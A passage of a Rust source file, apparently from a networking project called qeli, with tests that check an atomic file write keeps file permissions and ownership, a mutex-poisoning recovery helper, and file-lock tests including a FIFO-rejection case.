            b"nameserver 8.8.8.8
",
        )
        .unwrap();
        let mode = std::fs::metadata(&public).unwrap().permissions().mode() & 0o777;
        assert_eq!(
            mode, 0o644,
            "a public file must stay readable, got {mode:o}"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    /// A root-run atomic write must not steal ownership of the file it replaces.
    ///
    /// `rename` swaps in a new inode owned by the writer, so `sudo qeli add-client` used to
    /// flip `/etc/qeli/users.conf` from `qeli:qeli` to `root:root`. The failure surfaced
    /// much later and elsewhere — the panel, running as `qeli`, could no longer take the
    /// lock sidecar (which is chowned to match the file it guards) and reported that it
    /// could not issue a QR or link. (Field report 2026-07-25, item 2.)
    ///
    /// `#[ignore]` because it needs root to chown at all: run it explicitly with
    /// `cargo test --lib -- --ignored atomic_write_preserves_owner`.
    #[test]
    #[ignore = "requires root (chown)"]
    #[cfg(unix)]
    fn atomic_write_preserves_owner() {
        use std::os::unix::fs::MetadataExt;

        if unsafe { libc::geteuid() } != 0 {
            eprintln!("skipped: not root");
            return;
        }
        // `nobody` exists on every distro this server targets.
        const NOBODY_UID: u32 = 65534;
        const NOBODY_GID: u32 = 65534;

        let path = std::env::temp_dir().join("qeli-atomic-owner-test.conf");
        let _ = std::fs::remove_file(&path);
        std::fs::write(&path, b"original").expect("seed the target");
        let c = std::ffi::CString::new(path.to_string_lossy().as_bytes()).unwrap();
        assert_eq!(
            unsafe { libc::chown(c.as_ptr(), NOBODY_UID, NOBODY_GID) },
            0,
            "could not chown the fixture"
        );

        // Now replace it AS ROOT, exactly as `sudo qeli add-client` does.
        write_atomic(&path, b"replaced").expect("atomic write");

        let m = std::fs::metadata(&path).expect("stat after replace");
        assert_eq!(std::fs::read(&path).unwrap(), b"replaced");
        assert_eq!(m.uid(), NOBODY_UID, "the replace stole ownership (uid)");
        assert_eq!(m.gid(), NOBODY_GID, "the replace stole ownership (gid)");

        let _ = std::fs::remove_file(&path);
    }
}

/// Lock a Mutex, recovering the inner value if a prior holder panicked.
/// Logs a warning on poisoning so silent corruption is at least observable.
///
/// Lives in `util`, not `server`: the server half standardised on this while the client
/// half used raw `.lock().unwrap()` in a dozen places on the bonded-stream control path —
/// not by choice, but because `crate::server` is compiled out of the client-only build. In
/// any build with `panic = unwind` (which the FFI cdylib forces, so its guards work) one
/// panicked task then poisoned the mutex and every later lock panicked too, including the
/// teardown path that restores DNS and routes. (Audit 2026-08-04.)
pub fn lock_or_recover<'a, T>(
    m: &'a std::sync::Mutex<T>,
    where_: &'static str,
) -> std::sync::MutexGuard<'a, T> {
    match m.lock() {
        Ok(g) => g,
        Err(poisoned) => {
            log::warn!("mutex poisoned in {} — recovering", where_);
            poisoned.into_inner()
        }
    }
}

#[cfg(all(test, unix))]
mod file_lock_tests {
    use super::*;
    use std::{
        os::unix::fs::OpenOptionsExt,
        time::{Duration, Instant},
    };
    struct Fixture(std::path::PathBuf);
    impl Fixture {
        fn new() -> Self {
            let dir = std::env::temp_dir().join(format!(
                "qeli-file-lock-{}-{}",
                std::process::id(),
                rand::random::<u64>()
            ));
            std::fs::create_dir(&dir).unwrap();
            Self(dir)
        }
        fn path(&self) -> std::path::PathBuf {
            self.0.join("state")
        }
    }
    impl Drop for Fixture {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }
    #[test]
    fn contention_deadline_preserves_owner_and_release_allows_retry() {
        let f = Fixture::new();
        let owner = FileLock::acquire(f.path()).unwrap();
        let started = Instant::now();
        assert!(FileLock::acquire_timeout(f.path(), Duration::from_millis(30)).is_err());
        assert!(started.elapsed() < Duration::from_secs(2));
        assert!(FileLock::acquire_timeout(f.path(), Duration::ZERO)
            .err()
            .unwrap()
            .is::<super::FileLockTimeout>());
        drop(owner);
        // A parallel subprocess may briefly inherit the fd between fork and exec
        // despite CLOEXEC. Wait for that inherited reference instead of assuming
        // release is immediately observable by a zero-duration probe.
        FileLock::acquire_timeout(f.path(), Duration::from_secs(1)).unwrap();
    }
    #[test]
    fn fifo_lock_is_rejected_before_waiting_for_a_peer() {
        let f = Fixture::new();
        let fifo = f.path().with_extension("lock");
        let c = std::ffi::CString::new(fifo.as_os_str().as_encoded_bytes()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        let path = f.path();
        let (send, receive) = std::sync::mpsc::channel();
        let child = std::thread::spawn(move || {
            send.send(FileLock::acquire(path).is_err()).unwrap();
        });
        let immediate = receive.recv_timeout(Duration::from_millis(300));
        // Unblock the old O_WRONLY FIFO implementation so a failing regression cannot hang.
        let _reader = if immediate.is_err() {
            Some(
                std::fs::OpenOptions::new()
                    .read(true)
                    .custom_flags(libc::O_NONBLOCK)
                    .open(&fifo)
                    .unwrap(),
            )
        } else {
            None
        };
        child.join().unwrap();
        assert_eq!(
            immediate,
            Ok(true),
            "FIFO open waited before metadata rejection"
        );
        assert_eq!(std::fs::symlink_metadata(&fifo).unwrap().len(), 0);
    }
}

#[cfg(test)]
#[path = "util/atomic_file_tests.rs"]
mod atomic_file_tests;
